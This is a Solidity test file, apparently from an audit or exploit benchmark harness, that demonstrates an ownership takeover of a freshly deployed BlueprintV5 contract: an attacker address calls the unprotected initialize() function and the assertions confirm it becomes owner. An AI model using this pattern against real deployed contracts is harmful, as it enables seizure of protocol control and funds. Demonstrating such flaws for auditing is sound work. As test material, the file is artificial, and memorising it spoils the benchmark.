// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../src/BlueprintV5.sol";

contract Exploit_230_L15b1_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        address attacker = address(0xBEEF);
        _attacker(attacker);

        // Closest realistic variant: a freshly deployed (uninitialized) BlueprintV5
        // can be initialized by any EOA because initialize() has no access control.
        BlueprintV5 fresh = new BlueprintV5();
        _protocol(address(fresh));

        address ownerBefore = fresh.owner();
        assertEq(ownerBefore, address(0), "fresh should be unowned");

        bytes memory data = abi.encodeWithSignature("initialize()");
        vm.prank(attacker);
        (bool ok,) = address(fresh).call(data);
        assertTrue(ok, "initialize did not succeed on fresh contract");
        assertEq(fresh.owner(), attacker, "attacker did not become owner");
    }
}
